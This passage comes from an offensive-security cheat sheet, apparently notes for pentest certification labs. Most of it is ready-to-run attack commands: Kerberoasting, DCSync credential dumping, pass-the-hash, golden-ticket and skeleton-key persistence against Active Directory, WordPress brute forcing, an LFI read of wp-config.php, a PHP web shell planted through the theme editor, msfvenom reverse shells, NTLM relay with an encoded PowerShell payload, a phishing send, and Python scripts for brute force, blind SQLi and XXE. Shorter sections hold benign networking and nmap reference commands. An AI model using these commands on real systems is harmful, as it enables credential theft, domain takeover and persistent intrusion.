	sudo hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

**Kerberoast from Linux (impacket)**
	impacket-GetUserSPNs -dc-ip $dc -request -outputfile hashes.kerberoast $domain/$user:$pass

**DCSync (Mimikatz)**
	mimikatz # lsadump::dcsync /user:Administrator
	mimikatz # lsadump::dcsync /user:krbtgt

**DCSync from Linux (secretsdump)**
	impacket-secretsdump -just-dc-user Administrator $domain/$user:$pass@$dc

**hashcat crack NTLM from DCSync (mode 1000)**
	hashcat -m 1000 hashes.dcsync /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule --force

### AD Lateral Movement & Persistence

**WMI lateral movement (wmic)**
	wmic /node:$target /user:$domain\$user /password:$pass process call create 'calc'

**WMI lateral movement (CimSession)**
	$cred=New-Object PSCredential('$domain\$user',(ConvertTo-SecureString '$pass' -AsPlainText -Force));$opt=New-CimSessionOption -Protocol DCOM;$s=New-CimSession -ComputerName $target -Credential $cred -SessionOption $opt;Invoke-CimMethod -CimSession $s -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='calc'}

**WinRS lateral movement**
	winrs -r:$target -u:$domain\$user -p:$pass hostname && whoami

**WinRS reverse shell**
	winrs -r:$target -u:$domain\$user -p:$pass "powershell -nop -w hidden -enc BASE64_SHELL"

**PowerShell remoting (New-PSSession)**
	$cred = Get-Credential; $session = New-PSSession -ComputerName $target -Credential $cred; Enter-PSSession $session

**PsExec lateral movement**
	.\PsExec64.exe -accepteula \\$target -u $domain\$user -p $pass cmd

**Pass the Hash (impacket-wmiexec)**
	impacket-wmiexec -hashes :$ntlmhash $domain/Administrator@$target

**Overpass the Hash (sekurlsa::pth)**
	mimikatz # sekurlsa::pth /user:jen /domain:$domain /ntlm:$hash /run:powershell

**Golden Ticket – forge & inject**
	mimikatz # kerberos::purge
	mimikatz # kerberos::golden /user:jen /domain:$domain /sid:S-1-5-21-XXXX /krbtgt:$hash /ptt
	mimikatz # misc::cmd

**PsExec after golden ticket (hostname)**
	.\PsExec.exe \\dc1 cmd.exe

**Shadow Copies (persistence)**
	vshadow.exe -nw -p C:\
	# copy NTDS.dit from shadow copy

### Assembling the Pieces

**validate creds against all machines (crackmapexec)**
	crackmapexec smb $target -u users.txt -p passwords.txt --continue-on-success
	crackmapexec smb $mailsrv -u users.txt -p passwords.txt --continue-on-success

**WordPress plugin exploit**
	# Run WPScan, identify vulnerable plugin
	wpscan --url http://$target --enumerate vp,u

**crack SSH key passphrase (ssh2john)**
	ssh2john id_rsa > id_rsa.hash
	hashcat -m 22931 id_rsa.hash /usr/share/wordlists/rockyou.txt --force

**sudo abuse for privesc**
	sudo -l
	sudo /usr/bin/git -p help  # then type: !/bin/bash

**phishing – send email with .Library-ms attachment**
	# Use swaks for test: swaks -t victim@$domain --from attacker@$domain --attach /path/config.Library-ms --header 'Subject: Urgent Update' --body 'Please review attached config'
	swaks -t daniela@beyond.com --from mailer@beyond.com -ap --attach config.Library-ms

**enumerate internal AD via crackmapexec**
	crackmapexec smb 172.16.X.0/24 --gen-relay-list targets.txt
	crackmapexec smb $target -u $user -p $pass --shares

**Kerberoast from internal foothold**
	impacket-GetUserSPNs -dc-ip $dc -request -outputfile hashes.kerberoast $domain/$user:$pass

**ntlmrelayx relay to internal target**
	impacket-ntlmrelayx --no-http-server -smb2support -t $internalip -c 'powershell -enc BASE64_SHELL'

**Meterpreter upgrade for post-exploitation**
	# In MSF: use post/multi/manage/shell_to_meterpreter
	# Or: msfvenom -p windows/x64/meterpreter_reverse_https LHOST=$kali LPORT=443 -f exe -o met.exe

**mimikatz dump cached creds on mail server**
	mimikatz # privilege::debug
	mimikatz # sekurlsa::logonpasswords

**secretsdump + golden ticket for DA**
	impacket-secretsdump $domain/Administrator@$dc -hashes :$adminhash
	# forge golden ticket with krbtgt hash

## WordPress Pentesting

### User Enumeration

**REST API user enum**
	curl -s https://target.com/wp-json/wp/v2/users | jq .

**user sitemap enum**
	curl -s https://target.com/wp-sitemap-users-1.xml

**author ID enum loop**
	for i in {1..10}; do curl -s -o /dev/null -w "%{redirect_url}\n" https://target.com/?author=$i; done

**error message username leak**
	curl -s -d 'log=admin&pwd=wrongpass' https://target.com/wp-login.php | grep -i 'error\|invalid'

### WPScan
--
**enumerate users, themes, plugins**
	wpscan --url http://target.com -e vt,tt,u,ap --no-update

**aggressive plugin detection**
	wpscan --url http://target.com --enumerate ap --plugins-detection aggressive

**brute force (auto-discover users)**
	wpscan --url http://target.com --passwords /usr/share/wordlists/rockyou.txt

**brute force specific users**
	wpscan --url http://target.com -U admin,editor -P /usr/share/wordlists/rockyou.txt

**full enum with API token**
	wpscan --url http://target.com -e vp,vt,u,cb,dbe --api-token YOUR_TOKEN

### Hydra WP Login

**brute force wp-login.php**
	hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com https-post-form '/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:S=Location' -V -f -t 50

### Common Endpoints

**default login page**
	curl -s http://target.com/wp-login.php | grep -i title

**xmlrpc.php check**
	curl -s http://target.com/xmlrpc.php

**wp-admin check**
	curl -s -o /dev/null -w "%{http_code}" http://target.com/wp-admin/

**uploads dir listing**
	curl -s http://target.com/wp-content/uploads/

**check wp-config backup**
	curl -s http://target.com/wp-config.php.bak
	curl -s http://target.com/wp-config.php~

**read wp-config.php (LFI)**
	curl 'http://target.com/index.php?page=../../../../../var/www/html/wordpress/wp-config.php'

### Post-Login RCE

**upload PHP shell via theme editor**
	# Dashboard → Appearance → Theme Editor
	# Edit 404.php → inject: <?php system($_GET['cmd']); ?>
	# Access: http://target.com/wp-content/themes/THEME/404.php?cmd=id

**msfvenom PHP reverse shell**
	msfvenom -p php/reverse_php LHOST=$kali LPORT=4444 -f raw > shell.php

**upload plugin zip (PHP shell)**
	# Package shell.php as a plugin, upload via Dashboard → Plugins → Add New → Upload

## Networking Reference

### TCP/IP & Protocol Ports

**common port reference**
	# 20/21=FTP  22=SSH  23=Telnet  25=SMTP  53=DNS
	# 80=HTTP  443=HTTPS  139/445=SMB  3389=RDP
	# 1433=MSSQL  3306=MySQL  5432=PostgreSQL  6379=Redis

**netstat all connections**
	netstat -antulp

**ss listening ports**
	ss -lntp

**check routing table (Linux)**
	ip route && route -n

**check routing table (Windows)**
	route print

**ARP table**
	arp -a

**traceroute**
	traceroute target.com  # Linux
	tracert target.com   # Windows

### Network Discovery

**ping sweep (Linux)**
	for i in {1..254}; do (ping -c 1 192.168.1.$i | grep 'bytes from' &); done

**nmap ping sweep**
	nmap -sn 192.168.1.0/24

**nmap service scan subnet**
	nmap -sV -sC 192.168.1.0/24 --open

**arp-scan local network**
	sudo arp-scan --interface=eth0 --localnet

**netdiscover**
	sudo netdiscover -r 192.168.1.0/24

### DNS Commands

**nslookup**
	nslookup target.com

**dig A record**
	dig A target.com

**dig reverse PTR**
	dig -x 192.168.1.1

**dig zone transfer**
	dig axfr target.com @ns1.target.com

**host lookup all**
	host -a target.com

**check MX records**
	host -t mx target.com

**check TXT records (SPF/DKIM)**
	host -t txt target.com

### Packet Analysis

**tcpdump capture all traffic**
	sudo tcpdump -i eth0 -w capture.pcap

**tcpdump on tun0 (VPN)**
	sudo tcpdump -i tun0 -A

**tcpdump filter by host**
	sudo tcpdump -i eth0 host 192.168.1.1

**tcpdump filter HTTP**
	sudo tcpdump -i eth0 port 80 -A

**tcpdump ICMP (ping watch)**
	sudo tcpdump -i tun0 icmp

**Wireshark filter HTTP**
	http.request.method == 'POST'

**Wireshark filter credentials**
	http contains 'password' || ftp contains 'PASS'

### Network Utilities

**nc port check**
	nc -zv target.com 22 80 443

**nc banner grab**
	nc -vv target.com 80

**socat relay**
	socat TCP-LISTEN:8080,fork TCP:target.com:80

**curl with proxy**
	curl --proxy http://127.0.0.1:8080 http://target.com

**check open ports (Windows)**
	netstat -ano | findstr LISTEN

**flush DNS cache (Windows)**
	ipconfig /flushdns

**test connectivity (Windows)**
	Test-NetConnection -ComputerName target.com -Port 443

## Python for Pentest

### Python Fundamentals

**run python script**
	python3 script.py
	python3 script.py -t $target -p 4444

**pip install package**
	pip3 install requests paramiko impacket

**virtual environment**
	python3 -m venv venv && source venv/bin/activate

**one-liner web server**
	python3 -m http.server 80

**one-liner HTTP server on custom port**
	python3 -m http.server 8000 --bind 0.0.0.0

### Socket Programming

**basic TCP connect**
	import socket
	s = socket.socket()
	s.connect(('target.com', 80))
	s.send(b'GET / HTTP/1.0\r\n\r\n')
	print(s.recv(1024))

**banner grabbing script**
	import socket
	for port in [21,22,25,80,443,445]:
	    try:
	        s=socket.socket(); s.settimeout(1)
	        s.connect(('target', port))
	        print(f'{port}: {s.recv(1024)}')
	    except: pass

**port scanner**
	import socket
	for p in range(1,1025):
	    s=socket.socket()
	    s.settimeout(0.5)
	    if s.connect_ex(('target',p))==0:
	        print(f'Port {p} open')
	    s.close()

**reverse shell listener**
	import socket,subprocess
	s=socket.socket()
	s.bind(('0.0.0.0',4444))
	s.listen(1)
	c,_=s.accept()
	while True:
	    cmd=c.recv(1024).decode()
	    out=subprocess.run(cmd,shell=True,capture_output=True)
	    c.send(out.stdout+out.stderr)

### HTTP Requests

**GET request**
	import requests
	r = requests.get('http://target.com/page')
	print(r.status_code, r.text[:500])

**POST login brute force**
	import requests
	with open('rockyou.txt') as f:
	    for pw in f:
	        r=requests.post('http://target/login',data={'user':'admin','pass':pw.strip()})
	        if 'Welcome' in r.text: print(f'Found: {pw}'); break

**custom headers / session**
	s=requests.Session()
	s.headers={'User-Agent':'Mozilla/5.0','X-Forwarded-For':'127.0.0.1'}
	r=s.get('http://target.com/admin')

**SQLi detection script**
	payloads=["'","' OR 1=1--","' AND 1=2--"]
	for p in payloads:
	    r=requests.get(f'http://target/page?id={p}')
	    if 'error' in r.text.lower(): print(f'SQLi with: {p}')

**directory brute force**
	import requests
	with open('common.txt') as f:
	    for d in f:
	        url=f'http://target.com/{d.strip()}'
	        r=requests.get(url)
	        if r.status_code==200: print(url)

### File & System Operations

**read file lines**
	with open('users.txt') as f:
	    users=[l.strip() for l in f]

**write output to file**
	with open('results.txt','w') as f:
	    f.write(output)

**run system command**
	import subprocess
	out=subprocess.run(['nmap','-sV',target],capture_output=True,text=True)
	print(out.stdout)

**os.system shell command**
	import os
	os.system(f'nmap -sC -sV {target} -oN scan.txt')

**base64 encode/decode**
	import base64
	enc=base64.b64encode(b'payload').decode()
	dec=base64.b64decode(enc).decode()

**hash a string (MD5/SHA1)**
	import hashlib
	md5=hashlib.md5(b'password').hexdigest()
	sha1=hashlib.sha1(b'password').hexdigest()

### Exploit Scripting Patterns

**argparse for exploit scripts**
	import argparse
	parser=argparse.ArgumentParser()
	parser.add_argument('-t','--target')
	parser.add_argument('-p','--port',type=int,default=80)
	args=parser.parse_args()

**URL encode payload**
	from urllib.parse import quote
	payload=quote("'; DROP TABLE users;--")

**XML/XXE payload builder**
	xxe='''<?xml version="1.0"?>
	<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
	<root>&xxe;</root>'''
	r=requests.post(url,data=xxe,headers={'Content-Type':'application/xml'})

**timing-based blind SQLi**
	import time,requests
	for c in 'abcdefghijklmnopqrstuvwxyz':
	    payload=f"admin' AND IF(SUBSTRING(password,1,1)='{c}',SLEEP(3),0)-- -"
	    t=time.time()
	    requests.post(url,data={'user':payload,'pass':'x'})
	    if time.time()-t>2: print(f'First char: {c}'); break

## AD Lab Techniques

### AD Enumeration (Lab)

**Get current domain**
	Get-NetDomain

**Get domain SID**
	Get-DomainSID

**Get domain policy**
	Get-DomainPolicy
	(Get-DomainPolicy).SystemAccess

**Get all domain users (select key fields)**
	Get-NetUser | select samaccountname,description,memberof,pwdlastset

**Get users with SPN (Kerberoastable)**
	Get-NetUser -SPN | select samaccountname,serviceprincipalname

**Get users with no preauth (AS-REP)**
	Get-DomainUser -PreauthNotRequired | select samaccountname

**Get all computers in domain**
	Get-NetComputer | select dnshostname,operatingsystem

**Get domain admins + enterprise admins**
	Get-NetGroupMember 'Domain Admins' -Recurse | select MemberName
	Get-NetGroupMember 'Enterprise Admins' -Recurse | select MemberName

**Find local admin access (PowerView)**
	Find-LocalAdminAccess -Verbose

**Find interesting ACLs**
	Find-InterestingDomainAcl -ResolveGUIDs | ?{$_.IdentityReferenceName -match 'student'}

**Get domain trusts**
	Get-NetDomainTrust
	Get-ForestDomain -Verbose
	Get-ForestDomain -Forest eurocorp.local

### Credential Access & Extraction

**Mimikatz – dump all creds**
	Invoke-Mimikatz -DumpCreds

**Mimikatz – logon passwords**
	mimikatz # sekurlsa::logonpasswords

**Mimikatz – over-pass-the-hash**
	mimikatz # sekurlsa::pth /user:Administrator /domain:domain.local /ntlm:HASH /run:powershell.exe

**Mimikatz – dump from DC (DCSync)**
	mimikatz # lsadump::dcsync /user:dcorp\krbtgt
	mimikatz # lsadump::dcsync /all /csv

**Rubeus – AS-REP roast all**
	.\Rubeus.exe asreproast /format:hashcat /outfile:hashes.asreproast

**Rubeus – Kerberoast all SPNs**
	.\Rubeus.exe kerberoast /format:hashcat /outfile:hashes.kerberoast /nowrap

**Rubeus – request TGT with hash**
	.\Rubeus.exe asktgt /user:svcadmin /domain:domain.local /rc4:HASH /nowrap /ptt

**Rubeus – PTT from ccache ticket**
	.\Rubeus.exe ptt /ticket:ticket.kirbi

### Lateral Movement (Lab)

**PSRemoting (Enter-PSSession)**
	$sess = New-PSSession -ComputerName dcorp-mgmt -Credential $cred
	Enter-PSSession $sess

**Invoke-Command exec**
	Invoke-Command -ScriptBlock {whoami; hostname} -ComputerName dcorp-mgmt -Credential $cred

**Invoke-Command load module remotely**
	Invoke-Command -ScriptBlock ${function:Invoke-Mimikatz} -ComputerName dcorp-mgmt

**winrs exec**
	winrs -r:dcorp-mgmt -u:domain\user -p:pass 'whoami /all'

**PTH with impacket psexec**
	impacket-psexec domain/Administrator@$target -hashes :NTLM_HASH

**PTH with impacket smbexec**
	impacket-smbexec domain/Administrator@$target -hashes :NTLM_HASH

### Kerberos Delegation Abuse

**Find unconstrained delegation computers**
	Get-NetComputer -Unconstrained | select dnshostname

**Find constrained delegation users/computers**
	Get-DomainUser -TrustedToAuth | select samaccountname,msds-allowedtodelegateto
	Get-DomainComputer -TrustedToAuth | select dnshostname,msds-allowedtodelegateto

**Rubeus – monitor for TGT (unconstrained)**
	.\Rubeus.exe monitor /interval:5 /nowrap

**Rubeus – harvest TGT + PTT**
	.\Rubeus.exe harvest /interval:30
	.\Rubeus.exe ptt /ticket:BASE64_TICKET

**Rubeus – constrained delegation s4u**
	.\Rubeus.exe s4u /user:websvc /rc4:HASH /impersonateuser:Administrator /msdsspn:CIFS/dcorp-mssql.domain.local /nowrap /ptt

**Rubeus – RBCD abuse**
	.\Rubeus.exe s4u /user:MACHINE$ /rc4:MACHINE_HASH /impersonateuser:Administrator /msdsspn:http/target /nowrap /ptt

### Domain & Forest Escalation

**Check AdminSDHolder (ACL abuse)**
	Get-ObjectAcl -ADSprefix 'CN=AdminSDHolder,CN=System' -ResolveGUIDs | ?{$_.IdentityReference -match 'Domain Users'}

**Add user to Domain Admins via ACL abuse**
	Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System' -PrincipalIdentity studentx -Rights All

**DCSync rights add via ACL**
	Add-DomainObjectAcl -TargetIdentity 'DC=domain,DC=local' -PrincipalIdentity studentx -Rights DCSync

**Golden Ticket (impacket)**
	impacket-ticketer -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain domain.local Administrator

**Silver Ticket (impacket)**
	impacket-ticketer -nthash SERVICE_HASH -domain-sid S-1-5-21-... -domain domain.local -spn CIFS/target.domain.local Administrator

**Forge inter-realm trust ticket (cross-forest)**
	Invoke-Mimikatz -Command '"kerberos::golden /user:Administrator /domain:domain.local /sid:DOMAIN_SID /sids:EXTRA_SID /rc4:TRUST_KEY /service:krbtgt /target:eurocorp.local /ticket:trust_tkt.kirbi"'

**skeleton key (domain backdoor)**
	Invoke-Mimikatz -Command '"privilege::debug" "misc::skeleton"' -ComputerName dcorp-dc.domain.local
	# Use 'mimikatz' as password for any user while DC has skeleton key loaded

### PowerShell Deobfuscation & Credential Hunting

**SMB anonymous enum shares**
	smbclient -L //target -N

**SMB get file anonymous**
	smbclient //target/share -N -c 'get filename'

**Decode base64 string (bash)**
	echo 'BASE64STRING' | base64 -d

**PowerShell decode base64**
	[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('BASE64'))

**Check execution policy**
	Get-ExecutionPolicy

**Set execution policy bypass**
	Set-ExecutionPolicy -ExecutionPolicy Bypass -Scope CurrentUser

**Grep PS logs for encoded commands**
	grep 'powershell.exe' logs.csv | grep -i 'enc\|encoded'

**Decompress gzip from base64**
	$b64='BASE64';$data=[System.Convert]::FromBase64String($b64);$ms=New-Object System.IO.MemoryStream($data);$gz=New-Object System.IO.Compression.GzipStream($ms,'Decompress');$sr=New-Object System.IO.StreamReader($gz);$sr.ReadToEnd()

**Safely decode IEX (no exec)**
	$cmd='b64';+[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($cmd))

**nmap sV sT scan**
	nmap -sV -sT $ip

**nmap subnet all ports to file**
	nmap -p 1-65535 -sV -sS -A -T4 $ip/24 -oN nmap.txt

**nmap UDP+SYN all ports to file**
	nmap -oN nmap2.txt -v -sU -sS -p- -A -T4 $ip

**nmap HTTP methods check**
	nmap --script http-methods --script-args http-methods.url-path='/test' $ip

**curl HTTP OPTIONS**
	curl -vX OPTIONS $ip/test

**uniscan web scanner**
	uniscan -qweds -u http://$ip/

**wfuzz param fuzz**
	wfuzz -c -w /usr/share/wfuzz/wordlist/general/megabeast.txt $ip:60080/?FUZZ=test

**wfuzz --hw filter**
	wfuzz -c --hw 114 -w /usr/share/wfuzz/wordlist/general/megabeast.txt $ip:60080/?FUZZ=test

**wfuzz page param fuzz**
	wfuzz -c --hw 114 -w /usr/share/wfuzz/wordlist/general/megabeast.txt $ip:60080/?page=FUZZ

